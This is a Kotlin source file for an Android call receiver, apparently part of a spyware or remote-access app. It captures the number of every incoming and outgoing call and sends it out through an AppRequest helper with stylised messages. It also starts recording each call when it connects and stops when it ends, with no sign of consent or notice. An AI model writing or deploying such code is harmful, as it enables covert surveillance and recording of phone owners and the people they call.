package kitty.xd.Receiver

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.telephony.TelephonyManager
import android.util.Log
import kitty.xd.Utils.AppActions
import kitty.xd.Utils.AppRequest

class CallReceiver : BroadcastReceiver() {
    companion object {
        private var isRecording = false
        private var lastNumber = "Unknown"
    }

    override fun onReceive(context: Context, intent: Intent) {
        val actions = AppActions(context)
        val request = AppRequest.getInstance(context)

        // Capture outgoing call number
        if (intent.action == Intent.ACTION_NEW_OUTGOING_CALL) {
            lastNumber = intent.getStringExtra(Intent.EXTRA_PHONE_NUMBER) ?: "Unknown"
            request.sendText(AppRequest.Text("📞 ᴏᴜᴛɢᴏɪɴɢ ᴄᴀʟʟ ᴛᴏ: $lastNumber"))
            return
        }

        if (intent.action == TelephonyManager.ACTION_PHONE_STATE_CHANGED) {
            val state = intent.getStringExtra(TelephonyManager.EXTRA_STATE)
            val incomingNumber = intent.getStringExtra(TelephonyManager.EXTRA_INCOMING_NUMBER)
            
            if (!incomingNumber.isNullOrEmpty()) {
                lastNumber = incomingNumber
            }

            when (state) {
                TelephonyManager.EXTRA_STATE_RINGING -> {
                    Log.i("CallReceiver", "Incoming call from: $lastNumber")
                    request.sendText(AppRequest.Text("📞 ɪɴᴄᴏᴍɪɴɢ ᴄᴀʟʟ ꜰʀᴏᴍ: $lastNumber"))
                }
                TelephonyManager.EXTRA_STATE_OFFHOOK -> {
                    // This state is triggered when a call is answered or when an outgoing call starts
                    if (!isRecording) {
                        Log.i("CallReceiver", "Call active. Starting recording...")
                        isRecording = true
                        actions.startCallRecording(lastNumber)
                    }
                }
                TelephonyManager.EXTRA_STATE_IDLE -> {
                    // Call ended
                    if (isRecording) {
                        Log.i("CallReceiver", "Call ended. Stopping recording...")
                        isRecording = false
                        actions.stopCallRecording()
                    }
                    lastNumber = "Unknown"
                }
            }
        }
    }
}
